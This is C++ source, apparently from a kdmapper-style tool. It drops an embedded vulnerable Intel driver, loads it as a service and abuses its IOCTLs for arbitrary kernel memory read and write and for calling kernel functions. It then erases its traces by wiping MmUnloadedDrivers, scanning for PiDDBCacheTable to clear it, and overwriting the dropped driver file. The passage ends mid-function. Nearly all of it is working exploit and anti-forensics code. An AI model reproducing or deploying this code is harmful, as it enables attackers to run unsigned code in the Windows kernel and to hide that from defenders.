#include "intel_driver.hpp"
#include <Windows.h>
#include <string>
#include <fstream>
#include <time.h>

#include "utils.hpp"
#include "intel_driver_resource.hpp"
#include "service.hpp"
#include "nt.hpp"
#include "portable_executable.hpp"

extern "C" NTSTATUS NTAPI RtlAdjustPrivilege(ULONG Privilege, BOOLEAN Enable, BOOLEAN CurrentThread, PBOOLEAN OldValue);

typedef struct _COPY_MEMORY_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved;
	uint64_t source;
	uint64_t destination;
	uint64_t length;
}COPY_MEMORY_BUFFER_INFO, * PCOPY_MEMORY_BUFFER_INFO;

typedef struct _FILL_MEMORY_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved1;
	uint32_t value;
	uint32_t reserved2;
	uint64_t destination;
	uint64_t length;
}FILL_MEMORY_BUFFER_INFO, * PFILL_MEMORY_BUFFER_INFO;

typedef struct _GET_PHYS_ADDRESS_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved;
	uint64_t return_physical_address;
	uint64_t address_to_translate;
}GET_PHYS_ADDRESS_BUFFER_INFO, * PGET_PHYS_ADDRESS_BUFFER_INFO;

typedef struct _MAP_IO_SPACE_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved;
	uint64_t return_value;
	uint64_t return_virtual_address;
	uint64_t physical_address_to_map;
	uint32_t size;
}MAP_IO_SPACE_BUFFER_INFO, * PMAP_IO_SPACE_BUFFER_INFO;

typedef struct _UNMAP_IO_SPACE_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved1;
	uint64_t reserved2;
	uint64_t virt_address;
	uint64_t reserved3;
	uint32_t number_of_bytes;
}UNMAP_IO_SPACE_BUFFER_INFO, * PUNMAP_IO_SPACE_BUFFER_INFO;

static std::string cachedDriverName = "";

std::wstring intel_driver::GetDriverNameW() {
	if (cachedDriverName.empty()) {
		char buffer[100]{};
		static const char alphanum[] =
			"abcdefghijklmnopqrstuvwxyz"
			"ABCDEFGHIJKLMNOPQRSTUVWXYZ";
		int len = rand() % 20 + 10;
		for (int i = 0; i < len; ++i)
			buffer[i] = alphanum[rand() % (sizeof(alphanum) - 1)];
		cachedDriverName = buffer;
	}

	std::wstring name(cachedDriverName.begin(), cachedDriverName.end());
	return name;
}

std::wstring intel_driver::GetDriverPath() {
	std::wstring temp = utils::GetFullTempPath();
	if (temp.empty()) {
		return L"";
	}
	return temp + L"\\" + GetDriverNameW() + L".sys";
}

bool intel_driver::IsRunning() {
	const HANDLE file_handle = CreateFileW(L"\\\\.\\Nal", FILE_ANY_ACCESS, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
	if (file_handle != nullptr && file_handle != INVALID_HANDLE_VALUE)
	{
		CloseHandle(file_handle);
		return true;
	}
	return false;
}

LONG intel_driver::AcquireDebugPrivilege() {
	ULONG SE_DEBUG_PRIVILEGE = 20UL;
	BOOLEAN SeDebugWasEnabled;
	NTSTATUS Status = RtlAdjustPrivilege(SE_DEBUG_PRIVILEGE, TRUE, FALSE, &SeDebugWasEnabled);
	if (!NT_SUCCESS(Status)) {
		kdmLog(L"[-] Failed to acquire SE_DEBUG_PRIVILEGE" << std::endl);
	}
	return Status;
}

HANDLE intel_driver::Load() {
	srand((unsigned)time(NULL) * GetCurrentThreadId());

	std::cout << "[Driver] Step 1: Checking if driver already loaded..." << std::endl;
	if (intel_driver::IsRunning()) {
		std::cout << "[Driver] WARNING: Device\\Nal is already occupied." << std::endl;
		std::cout << "[Driver] Driver appears to be already loaded from previous run" << std::endl;
		std::cout << "[Driver] Attempting to connect to existing driver..." << std::endl;
		
		HANDLE hExistingDevice = CreateFileW(L"\\\\.\\Nal", GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
		if (hExistingDevice && hExistingDevice != INVALID_HANDLE_VALUE) {
			std::cout << "[Driver] SUCCESS: Connected to existing driver!" << std::endl;
			return hExistingDevice;
		}
		std::cout << "[Driver] ERROR: Failed to connect to existing driver" << std::endl;
		std::cout << "[Driver] Please restart your computer to clear the driver" << std::endl;
		return INVALID_HANDLE_VALUE;
	}
	std::cout << "[Driver] Step 1: OK - Driver not loaded" << std::endl;

	std::cout << "[Driver] Step 2: Getting driver path..." << std::endl;
	std::wstring driver_path = GetDriverPath();
	if (driver_path.empty()) {
		std::cout << "[Driver] ERROR: Can't find temp folder" << std::endl;
		return INVALID_HANDLE_VALUE;
	}
	std::wcout << L"[Driver] Driver path: " << driver_path << std::endl;

	_wremove(driver_path.c_str());

	std::cout << "[Driver] Step 3: Creating driver file from memory..." << std::endl;
	if (!utils::CreateFileFromMemory(driver_path, reinterpret_cast<const char*>(intel_driver_resource::driver), sizeof(intel_driver_resource::driver))) {
		std::cout << "[Driver] ERROR: Failed to create vulnerable driver file" << std::endl;
		std::cout << "[Driver] Possible: Anti-virus blocked, or no write permission to temp folder" << std::endl;
		return INVALID_HANDLE_VALUE;
	}
	std::cout << "[Driver] Step 3: OK - Driver file created (" << sizeof(intel_driver_resource::driver) << " bytes)" << std::endl;
	
	// Verify the driver file was written correctly
	DWORD fileAttr = GetFileAttributesW(driver_path.c_str());
	if (fileAttr == INVALID_FILE_ATTRIBUTES) {
		std::cout << "[Driver] WARNING: Driver file not found after creation!" << std::endl;
	} else {
		HANDLE hFile = CreateFileW(driver_path.c_str(), GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
		if (hFile != INVALID_HANDLE_VALUE) {
			DWORD fileSize = GetFileSize(hFile, NULL);
			CloseHandle(hFile);
			std::cout << "[Driver] Verified driver file size: " << fileSize << " bytes" << std::endl;
			if (fileSize != sizeof(intel_driver_resource::driver)) {
				std::cout << "[Driver] WARNING: File size mismatch! Expected: " << sizeof(intel_driver_resource::driver) << std::endl;
			}
		}
	}

	std::cout << "[Driver] Step 4: Acquiring debug privilege..." << std::endl;
	auto status = AcquireDebugPrivilege();
	if (!NT_SUCCESS(status)) {
		std::cout << "[Driver] ERROR: Failed to acquire SeDebugPrivilege" << std::endl;
		_wremove(driver_path.c_str());
		return INVALID_HANDLE_VALUE;
	}
	std::cout << "[Driver] Step 4: OK - Debug privilege acquired" << std::endl;

	std::cout << "[Driver] Step 5: Registering and starting driver service..." << std::endl;
	status = service::RegisterAndStart(driver_path, GetDriverNameW());
	if (!NT_SUCCESS(status)) {
		std::cout << "[Driver] ERROR: Failed to register and start driver service" << std::endl;
		std::cout << "[Driver] Possible causes:" << std::endl;
		std::cout << "[Driver]   - Test Signing Mode NOT enabled (run: bcdedit /set testsigning on)" << std::endl;
		std::cout << "[Driver]   - Secure Boot enabled (disable in BIOS)" << std::endl;
		std::cout << "[Driver]   - Driver signature enforcement enabled" << std::endl;
		_wremove(driver_path.c_str());
		return INVALID_HANDLE_VALUE;
	}
	std::cout << "[Driver] Step 5: OK - Driver service started" << std::endl;

	std::cout << "[Driver] Step 6: Opening device handle..." << std::endl;
	HANDLE hDevice = CreateFileW(L"\\\\.\\Nal", GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);

	if (!hDevice || hDevice == INVALID_HANDLE_VALUE)
	{
		DWORD err = GetLastError();
		std::cout << "[Driver] ERROR: Failed to open device handle, error code: " << err << std::endl;
		service::StopAndRemove(GetDriverNameW());
		_wremove(driver_path.c_str());
		return INVALID_HANDLE_VALUE;
	}

	std::cout << "[Driver] Step 6: OK - Driver loaded successfully!" << std::endl;
	return hDevice;
}

bool intel_driver::Unload(HANDLE device_handle) {
	kdmLog(L"[<] Unloading vulnerable driver" << std::endl);

	if (device_handle && device_handle != INVALID_HANDLE_VALUE) {
		CloseHandle(device_handle);
	}

	auto status = service::StopAndRemove(GetDriverNameW());
	if (!NT_SUCCESS(status)) {
		kdmLog(L"[-] Failed to stop and remove service" << std::endl);
	}

	std::wstring driver_path = GetDriverPath();

	std::ofstream file_ofstream(driver_path.c_str(), std::ios_base::out | std::ios_base::binary);
	if (file_ofstream.is_open()) {
		int newFileLen = sizeof(intel_driver_resource::driver) + (((long long)rand() * (long long)rand()) % 2000000 + 1000);
		BYTE* randomData = new BYTE[newFileLen];
		for (size_t i = 0; i < newFileLen; i++) {
			randomData[i] = (BYTE)(rand() % 255);
		}
		file_ofstream.write((char*)randomData, newFileLen);
		file_ofstream.close();
		delete[] randomData;
		kdmLog(L"[+] Vulnerable driver data destroyed" << std::endl);
	}

	_wremove(driver_path.c_str());

	return true;
}

bool intel_driver::MemCopy(HANDLE device_handle, uint64_t destination, uint64_t source, uint64_t size) {
	if (!destination || !source || !size)
		return false;

	COPY_MEMORY_BUFFER_INFO copy_memory_buffer = { 0 };

	copy_memory_buffer.case_number = 0x33;
	copy_memory_buffer.source = source;
	copy_memory_buffer.destination = destination;
	copy_memory_buffer.length = size;

	DWORD bytes_returned = 0;
	return DeviceIoControl(device_handle, ioctl1, &copy_memory_buffer, sizeof(copy_memory_buffer), nullptr, 0, &bytes_returned, nullptr);
}

bool intel_driver::SetMemory(HANDLE device_handle, uint64_t address, uint32_t value, uint64_t size) {
	if (!address || !size)
		return false;

	FILL_MEMORY_BUFFER_INFO fill_memory_buffer = { 0 };

	fill_memory_buffer.case_number = 0x30;
	fill_memory_buffer.destination = address;
	fill_memory_buffer.value = value;
	fill_memory_buffer.length = size;

	DWORD bytes_returned = 0;
	return DeviceIoControl(device_handle, ioctl1, &fill_memory_buffer, sizeof(fill_memory_buffer), nullptr, 0, &bytes_returned, nullptr);
}

bool intel_driver::GetPhysicalAddress(HANDLE device_handle, uint64_t address, uint64_t* out_physical_address) {
	if (!address)
		return false;

	GET_PHYS_ADDRESS_BUFFER_INFO get_phys_address_buffer = { 0 };

	get_phys_address_buffer.case_number = 0x25;
	get_phys_address_buffer.address_to_translate = address;

	DWORD bytes_returned = 0;

	if (!DeviceIoControl(device_handle, ioctl1, &get_phys_address_buffer, sizeof(get_phys_address_buffer), nullptr, 0, &bytes_returned, nullptr))
		return false;

	*out_physical_address = get_phys_address_buffer.return_physical_address;
	return true;
}

uint64_t intel_driver::MapIoSpace(HANDLE device_handle, uint64_t physical_address, uint32_t size) {
	if (!physical_address || !size)
		return 0;

	MAP_IO_SPACE_BUFFER_INFO map_io_space_buffer = { 0 };

	map_io_space_buffer.case_number = 0x19;
	map_io_space_buffer.physical_address_to_map = physical_address;
	map_io_space_buffer.size = size;

	DWORD bytes_returned = 0;

	if (!DeviceIoControl(device_handle, ioctl1, &map_io_space_buffer, sizeof(map_io_space_buffer), nullptr, 0, &bytes_returned, nullptr))
		return 0;

	return map_io_space_buffer.return_virtual_address;
}

bool intel_driver::UnmapIoSpace(HANDLE device_handle, uint64_t address, uint32_t size) {
	if (!address || !size)
		return false;

	UNMAP_IO_SPACE_BUFFER_INFO unmap_io_space_buffer = { 0 };

	unmap_io_space_buffer.case_number = 0x1A;
	unmap_io_space_buffer.virt_address = address;
	unmap_io_space_buffer.number_of_bytes = size;

	DWORD bytes_returned = 0;

	return DeviceIoControl(device_handle, ioctl1, &unmap_io_space_buffer, sizeof(unmap_io_space_buffer), nullptr, 0, &bytes_returned, nullptr);
}

bool intel_driver::ReadMemory(HANDLE device_handle, uint64_t address, void* buffer, uint64_t size) {
	return MemCopy(device_handle, reinterpret_cast<uint64_t>(buffer), address, size);
}

bool intel_driver::WriteMemory(HANDLE device_handle, uint64_t address, void* buffer, uint64_t size) {
	return MemCopy(device_handle, address, reinterpret_cast<uint64_t>(buffer), size);
}

bool intel_driver::WriteToReadOnlyMemory(HANDLE device_handle, uint64_t address, void* buffer, uint32_t size) {
	if (!address || !buffer || !size)
		return false;

	uint64_t physical_address = 0;

	if (!GetPhysicalAddress(device_handle, address, &physical_address)) {
		kdmLog(L"[-] Failed to translate virtual address 0x" << reinterpret_cast<void*>(address) << std::endl);
		return false;
	}

	const uint64_t mapped_physical_memory = MapIoSpace(device_handle, physical_address, size);

	if (!mapped_physical_memory) {
		kdmLog(L"[-] Failed to map IO space 0x" << reinterpret_cast<void*>(physical_address) << std::endl);
		return false;
	}

	bool result = WriteMemory(device_handle, mapped_physical_memory, buffer, size);

	UnmapIoSpace(device_handle, mapped_physical_memory, size);

	return result;
}

uint64_t intel_driver::AllocatePool(HANDLE device_handle, nt::POOL_TYPE pool_type, uint64_t size) {
	if (!size)
		return 0;

	uint64_t kernel_ExAllocatePool = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "ExAllocatePoolWithTag");

	if (!kernel_ExAllocatePool) {
		kdmLog(L"[!] Failed to find ExAllocatePoolWithTag" << std::endl);
		return 0;
	}

	uint64_t allocated_pool = 0;

	if (!CallKernelFunction(device_handle, &allocated_pool, kernel_ExAllocatePool, pool_type, size, 'BwtE'))
		return 0;

	return allocated_pool;
}

bool intel_driver::FreePool(HANDLE device_handle, uint64_t address) {
	if (!address)
		return false;

	uint64_t kernel_ExFreePool = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "ExFreePool");

	if (!kernel_ExFreePool) {
		kdmLog(L"[!] Failed to find ExFreePool" << std::endl);
		return false;
	}

	return CallKernelFunction<void>(device_handle, nullptr, kernel_ExFreePool, address);
}

uint64_t intel_driver::GetKernelModuleExport(HANDLE device_handle, uint64_t kernel_module_base, const std::string& function_name) {
	if (!kernel_module_base)
		return 0;

	IMAGE_DOS_HEADER dos_header = { 0 };
	IMAGE_NT_HEADERS64 nt_headers = { 0 };

	if (!ReadMemory(device_handle, kernel_module_base, &dos_header, sizeof(dos_header)) || dos_header.e_magic != IMAGE_DOS_SIGNATURE ||
		!ReadMemory(device_handle, kernel_module_base + dos_header.e_lfanew, &nt_headers, sizeof(nt_headers)) || nt_headers.Signature != IMAGE_NT_SIGNATURE)
		return 0;

	const auto export_base = nt_headers.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
	const auto export_base_size = nt_headers.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;

	if (!export_base || !export_base_size)
		return 0;

	const auto export_data = reinterpret_cast<PIMAGE_EXPORT_DIRECTORY>(VirtualAlloc(nullptr, export_base_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));

	if (!ReadMemory(device_handle, kernel_module_base + export_base, export_data, export_base_size))
	{
		VirtualFree(export_data, 0, MEM_RELEASE);
		return 0;
	}

	const auto delta = reinterpret_cast<uint64_t>(export_data) - export_base;

	const auto name_table = reinterpret_cast<uint32_t*>(export_data->AddressOfNames + delta);
	const auto ordinal_table = reinterpret_cast<uint16_t*>(export_data->AddressOfNameOrdinals + delta);
	const auto function_table = reinterpret_cast<uint32_t*>(export_data->AddressOfFunctions + delta);

	for (auto i = 0u; i < export_data->NumberOfNames; ++i) {
		const std::string current_function_name = std::string(reinterpret_cast<char*>(name_table[i] + delta));

		if (!_stricmp(current_function_name.c_str(), function_name.c_str())) {
			const auto function_ordinal = ordinal_table[i];
			if (function_table[function_ordinal] <= 0x1000) {
				VirtualFree(export_data, 0, MEM_RELEASE);
				return 0;
			}
			const auto function_address = kernel_module_base + function_table[function_ordinal];

			if (function_address >= kernel_module_base + export_base && function_address <= kernel_module_base + export_base + export_base_size) {
				VirtualFree(export_data, 0, MEM_RELEASE);
				return 0;
			}

			VirtualFree(export_data, 0, MEM_RELEASE);
			return function_address;
		}
	}

	VirtualFree(export_data, 0, MEM_RELEASE);
	return 0;
}

PVOID intel_driver::ResolveRelativeAddress(HANDLE device_handle, _In_ PVOID Instruction, _In_ ULONG OffsetOffset, _In_ ULONG InstructionSize) {
	std::cout << "[ResolveRelativeAddress] Instruction=0x" << std::hex << (uintptr_t)Instruction << std::dec << std::endl;
	std::cout << "[ResolveRelativeAddress] OffsetOffset=" << OffsetOffset << ", InstructionSize=" << InstructionSize << std::endl;
	std::cout.flush();
	
	ULONG_PTR Instr = (ULONG_PTR)Instruction;
	LONG RipOffset = 0;
	
	ULONG_PTR readAddr = Instr + OffsetOffset;
	std::cout << "[ResolveRelativeAddress] Reading offset from kernel 0x" << std::hex << readAddr << std::dec << std::endl;
	std::cout.flush();
	
	if (!ReadMemory(device_handle, readAddr, &RipOffset, sizeof(LONG))) {
		std::cout << "[ResolveRelativeAddress] Failed to read from kernel memory!" << std::endl;
		return nullptr;
	}
	
	std::cout << "[ResolveRelativeAddress] RipOffset=" << RipOffset << std::endl;
	std::cout.flush();
	
	PVOID ResolvedAddr = (PVOID)(Instr + InstructionSize + RipOffset);
	
	std::cout << "[ResolveRelativeAddress] ResolvedAddr=0x" << std::hex << (uintptr_t)ResolvedAddr << std::dec << std::endl;
	std::cout.flush();
	
	return ResolvedAddr;
}

PVOID intel_driver::ResolveRelativeAddress(_In_ PVOID Instruction, _In_ ULONG OffsetOffset, _In_ ULONG InstructionSize) {
	ULONG_PTR Instr = (ULONG_PTR)Instruction;
	LONG RipOffset = 0;
	memcpy(&RipOffset, (PVOID)(Instr + OffsetOffset), sizeof(LONG));
	PVOID ResolvedAddr = (PVOID)(Instr + InstructionSize + RipOffset);
	return ResolvedAddr;
}

bool intel_driver::ExAcquireResourceExclusiveLite(HANDLE device_handle, PVOID Resource, BOOLEAN wait) {
	if (!Resource)
		return false;

	std::cout << "[ExAcquireResourceExclusiveLite] Getting kernel export..." << std::endl;
	std::cout.flush();
	
	uint64_t kernel_ExAcquireResourceExclusiveLite = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "ExAcquireResourceExclusiveLite");

	if (!kernel_ExAcquireResourceExclusiveLite) {
		std::cout << "[ExAcquireResourceExclusiveLite] Failed to find export" << std::endl;
		return false;
	}
	
	std::cout << "[ExAcquireResourceExclusiveLite] Export found at: 0x" << std::hex << kernel_ExAcquireResourceExclusiveLite << std::dec << std::endl;
	std::cout << "[ExAcquireResourceExclusiveLite] Calling kernel function..." << std::endl;
	std::cout.flush();

	BOOLEAN out;
	bool result = (CallKernelFunction(device_handle, &out, kernel_ExAcquireResourceExclusiveLite, Resource, wait) && out);
	
	std::cout << "[ExAcquireResourceExclusiveLite] Result: " << (result ? "SUCCESS" : "FAILED") << std::endl;
	return result;
}

bool intel_driver::ExReleaseResourceLite(HANDLE device_handle, PVOID Resource) {
	if (!Resource)
		return false;

	uint64_t kernel_ExReleaseResourceLite = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "ExReleaseResourceLite");

	if (!kernel_ExReleaseResourceLite) {
		kdmLog(L"[!] Failed to find ExReleaseResourceLite" << std::endl);
		return false;
	}

	return CallKernelFunction<void>(device_handle, nullptr, kernel_ExReleaseResourceLite, Resource);
}

BOOLEAN intel_driver::RtlDeleteElementGenericTableAvl(HANDLE device_handle, PVOID Table, PVOID Buffer) {
	if (!Table)
		return false;

	uint64_t kernel_RtlDeleteElementGenericTableAvl = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "RtlDeleteElementGenericTableAvl");

	if (!kernel_RtlDeleteElementGenericTableAvl) {
		kdmLog(L"[!] Failed to find RtlDeleteElementGenericTableAvl" << std::endl);
		return false;
	}

	bool out;
	return (CallKernelFunction(device_handle, &out, kernel_RtlDeleteElementGenericTableAvl, Table, Buffer) && out);
}

PVOID intel_driver::RtlLookupElementGenericTableAvl(HANDLE device_handle, nt::PRTL_AVL_TABLE Table, PVOID Buffer) {
	if (!Table)
		return nullptr;

	uint64_t kernel_RtlLookupElementGenericTableAvl = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "RtlLookupElementGenericTableAvl");

	if (!kernel_RtlLookupElementGenericTableAvl) {
		kdmLog(L"[!] Failed to find RtlLookupElementGenericTableAvl" << std::endl);
		return nullptr;
	}

	PVOID out;
	if (!CallKernelFunction(device_handle, &out, kernel_RtlLookupElementGenericTableAvl, Table, Buffer))
		return nullptr;

	return out;
}

nt::PiDDBCacheEntry* intel_driver::LookupEntry(HANDLE device_handle, nt::PRTL_AVL_TABLE PiDDBCacheTable, ULONG timestamp, const wchar_t* name) {
	nt::PiDDBCacheEntry localentry{};
	localentry.TimeDateStamp = timestamp;
	localentry.DriverName.Buffer = (PWSTR)name;
	localentry.DriverName.Length = (USHORT)(wcslen(name) * 2);
	localentry.DriverName.MaximumLength = localentry.DriverName.Length + 2;

	return (nt::PiDDBCacheEntry*)RtlLookupElementGenericTableAvl(device_handle, PiDDBCacheTable, (PVOID)&localentry);
}

uintptr_t intel_driver::FindPatternAtKernel(HANDLE device_handle, uintptr_t dwAddress, uintptr_t dwLen, BYTE* bMask, const char* szMask) {
	if (!dwAddress) {
		kdmLog(L"[-] No module address for pattern search" << std::endl);
		return 0;
	}

	if (dwLen > 1024 * 1024 * 1024) {
		kdmLog(L"[-] Can't search pattern, section too large" << std::endl);
		return 0;
	}

	std::cout << "[FindPatternAtKernel] Reading " << dwLen << " bytes from 0x" << std::hex << dwAddress << std::dec << std::endl;
	std::cout.flush();

	auto sectionData = std::make_unique<BYTE[]>(dwLen);
	if (!ReadMemory(device_handle, dwAddress, sectionData.get(), dwLen)) {
		kdmLog(L"[-] FindPatternAtKernel read failed" << std::endl);
		return 0;
	}

	std::cout << "[FindPatternAtKernel] Read complete, searching pattern..." << std::endl;
	std::cout.flush();

	auto result = utils::FindPattern((uintptr_t)sectionData.get(), dwLen, bMask, szMask);

	if (result <= 0) {
		std::cout << "[FindPatternAtKernel] Pattern not found" << std::endl;
		return 0;
	}
	result = dwAddress - (uintptr_t)sectionData.get() + result;
	std::cout << "[FindPatternAtKernel] Pattern found at: 0x" << std::hex << result << std::dec << std::endl;
	return result;
}

uintptr_t intel_driver::FindSectionAtKernel(HANDLE device_handle, const char* sectionName, uintptr_t modulePtr, PULONG size) {
	if (!modulePtr)
		return 0;
	BYTE headers[0x1000];
	if (!ReadMemory(device_handle, modulePtr, headers, 0x1000)) {
		kdmLog(L"[-] Failed to read module headers" << std::endl);
		return 0;
	}
	ULONG sectionSize = 0;
	uintptr_t section = (uintptr_t)utils::FindSection(sectionName, (uintptr_t)headers, &sectionSize);
	if (!section || !sectionSize) {
		kdmLog(L"[-] Failed to find section" << std::endl);
		return 0;
	}
	if (size)
		*size = sectionSize;
	return section - (uintptr_t)headers + modulePtr;
}

uintptr_t intel_driver::FindPatternInSectionAtKernel(HANDLE device_handle, const char* sectionName, uintptr_t modulePtr, BYTE* bMask, const char* szMask) {
	ULONG sectionSize = 0;
	uintptr_t section = FindSectionAtKernel(device_handle, sectionName, modulePtr, &sectionSize);
	return FindPatternAtKernel(device_handle, section, sectionSize, bMask, szMask);
}

bool intel_driver::ClearMmUnloadedDrivers(HANDLE device_handle) {
	ULONG buffer_size = 0;
	void* buffer = nullptr;

	static auto pNtQuerySystemInformation = (NTSTATUS(NTAPI*)(ULONG, PVOID, ULONG, PULONG))
		GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation");

	if (!pNtQuerySystemInformation)
		return false;

	NTSTATUS status = pNtQuerySystemInformation(static_cast<ULONG>(nt::SystemExtendedHandleInformation), buffer, buffer_size, &buffer_size);

	while (status == STATUS_INFO_LENGTH_MISMATCH)
	{
		if (buffer != nullptr)
			VirtualFree(buffer, 0, MEM_RELEASE);

		buffer = VirtualAlloc(nullptr, buffer_size, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
		status = pNtQuerySystemInformation(static_cast<ULONG>(nt::SystemExtendedHandleInformation), buffer, buffer_size, &buffer_size);
	}

	if (!NT_SUCCESS(status) || buffer == nullptr)
	{
		if (buffer != nullptr)
			VirtualFree(buffer, 0, MEM_RELEASE);
		return false;
	}

	uint64_t object = 0;

	auto system_handle_inforamtion = static_cast<nt::PSYSTEM_HANDLE_INFORMATION_EX>(buffer);

	for (auto i = 0u; i < system_handle_inforamtion->HandleCount; ++i)
	{
		const nt::SYSTEM_HANDLE current_system_handle = system_handle_inforamtion->Handles[i];

		if (current_system_handle.UniqueProcessId != (HANDLE)(DWORD_PTR)GetCurrentProcessId())
			continue;

		if ((HANDLE)current_system_handle.HandleValue == device_handle)
		{
			object = reinterpret_cast<uint64_t>(current_system_handle.Object);
			break;
		}
	}

	VirtualFree(buffer, 0, MEM_RELEASE);

	if (!object)
		return false;

	uint64_t device_object = 0;
	if (!ReadMemory(device_handle, object + 0x8, &device_object, sizeof(device_object)) || !device_object) {
		kdmLog(L"[!] Failed to find device_object" << std::endl);
		return false;
	}

	uint64_t driver_object = 0;
	if (!ReadMemory(device_handle, device_object + 0x8, &driver_object, sizeof(driver_object)) || !driver_object) {
		kdmLog(L"[!] Failed to find driver_object" << std::endl);
		return false;
	}

	uint64_t driver_section = 0;
	if (!ReadMemory(device_handle, driver_object + 0x28, &driver_section, sizeof(driver_section)) || !driver_section) {
		kdmLog(L"[!] Failed to find driver_section" << std::endl);
		return false;
	}

	UNICODE_STRING us_driver_base_dll_name = { 0 };
	if (!ReadMemory(device_handle, driver_section + 0x58, &us_driver_base_dll_name, sizeof(us_driver_base_dll_name)) || us_driver_base_dll_name.Length == 0) {
		kdmLog(L"[!] Failed to find driver name" << std::endl);
		return false;
	}

	auto unloadedName = std::make_unique<wchar_t[]>((ULONG64)us_driver_base_dll_name.Length / 2ULL + 1ULL);
	if (!ReadMemory(device_handle, (uintptr_t)us_driver_base_dll_name.Buffer, unloadedName.get(), us_driver_base_dll_name.Length)) {
		kdmLog(L"[!] Failed to read driver name" << std::endl);
		return false;
	}

	us_driver_base_dll_name.Length = 0;

	if (!WriteMemory(device_handle, driver_section + 0x58, &us_driver_base_dll_name, sizeof(us_driver_base_dll_name))) {
		kdmLog(L"[!] Failed to write driver name length" << std::endl);
		return false;
	}

	kdmLog(L"[+] MmUnloadedDrivers cleaned: " << unloadedName << std::endl);
	return true;
}

bool intel_driver::ClearPiDDBCacheTable(HANDLE device_handle) {
	std::cout << "[ClearPiDDBCacheTable] Starting for Windows 10 Build 26100..." << std::endl;
	uint64_t ntoskrnlAddr = utils::GetKernelModuleAddress("ntoskrnl.exe");
	if (!ntoskrnlAddr) {
		std::cout << "[ClearPiDDBCacheTable] Failed to find ntoskrnl.exe" << std::endl;
		return false;
	}
	std::cout << "[ClearPiDDBCacheTable] ntoskrnl.exe at: 0x" << std::hex << ntoskrnlAddr << std::dec << std::endl;
	
	uintptr_t PiDDBLockPtr = 0;
	uintptr_t PiDDBCacheTablePtr = 0;

	std::cout << "[ClearPiDDBCacheTable] Trying pattern set 1 (Win10 22H2+)..." << std::endl;
	PiDDBLockPtr = FindPatternInSectionAtKernel(device_handle, "PAGE", ntoskrnlAddr, 
		(PUCHAR)"\x48\x8B\x0D\x00\x00\x00\x00\x48\x85\xC9\x0F\x85\x00\x00\x00\x00\x48\x8D\x0D\x00\x00\x00\x00\xE8\x00\x00\x00\x00\xE8", 
		"xxx????xxxxx????xxx????x????x");
	if (PiDDBLockPtr) {
		PiDDBLockPtr += 16;
		std::cout << "[ClearPiDDBCacheTable] Found PiDDBLock pattern 1 at: 0x" << std::hex << PiDDBLockPtr << std::dec << std::endl;
	}

	if (!PiDDBLockPtr) {
		std::cout << "[ClearPiDDBCacheTable] Trying pattern set 2 (Win10 21H2)..." << std::endl;
		PiDDBLockPtr = FindPatternInSectionAtKernel(device_handle, "PAGE", ntoskrnlAddr, 
			(PUCHAR)"\x8B\xD8\x85\xC0\x0F\x88\x00\x00\x00\x00\x65\x48\x8B\x04\x25\x00\x00\x00\x00\x66\xFF\x88\x00\x00\x00\x00\xB2\x01\x48\x8D\x0D\x00\x00\x00\x00\xE8\x00\x00\x00\x00\x4C\x8B\x00\x24", 
			"xxxxxx????xxxxx????xxx????xxxxx????x????xx?x");
		if (PiDDBLockPtr) {
			PiDDBLockPtr += 28;
			std::cout << "[ClearPiDDBCacheTable] Found PiDDBLock pattern 2 at: 0x" << std::hex << PiDDBLockPtr << std::dec << std::endl;
		}
	}

	if (!PiDDBLockPtr) {
		std::cout << "[ClearPiDDBCacheTable] Trying pattern set 3 (Win11 24H2)..." << std::endl;
		PiDDBLockPtr = FindPatternInSectionAtKernel(device_handle, "PAGE", ntoskrnlAddr, 
			(PUCHAR)"\x48\x8D\x0D\x00\x00\x00\x00\xE8\x00\x00\x00\x00\x48\x8B\x0D\x00\x00\x00\x00\x33\xC0", 
			"xxx????x????xxx????xx");
		if (PiDDBLockPtr) {
			std::cout << "[ClearPiDDBCacheTable] Found PiDDBLock pattern 3 at: 0x" << std::hex << PiDDBLockPtr << std::dec << std::endl;
		}
	}

	std::cout << "[ClearPiDDBCacheTable] Searching for PiDDBCacheTable..." << std::endl;
	PiDDBCacheTablePtr = FindPatternInSectionAtKernel(device_handle, "PAGE", ntoskrnlAddr, 
		(PUCHAR)"\x66\x03\xD2\x48\x8D\x0D", "xxxxxx");
	if (PiDDBCacheTablePtr) {
		std::cout << "[ClearPiDDBCacheTable] Found PiDDBCacheTable pattern 1 at: 0x" << std::hex << PiDDBCacheTablePtr << std::dec << std::endl;
	}

	if (!PiDDBCacheTablePtr) {
		std::cout << "[ClearPiDDBCacheTable] Trying PiDDBCacheTable pattern 2..." << std::endl;
		PiDDBCacheTablePtr = FindPatternInSectionAtKernel(device_handle, "PAGE", ntoskrnlAddr, 
			(PUCHAR)"\x48\x8B\xF9\x33\xC0\x48\x8D\x0D", "xxxxxxxx");
		if (PiDDBCacheTablePtr) {
			PiDDBCacheTablePtr += 2;
			std::cout << "[ClearPiDDBCacheTable] Found PiDDBCacheTable pattern 2 at: 0x" << std::hex << PiDDBCacheTablePtr << std::dec << std::endl;
		}
	}

	if (!PiDDBCacheTablePtr) {
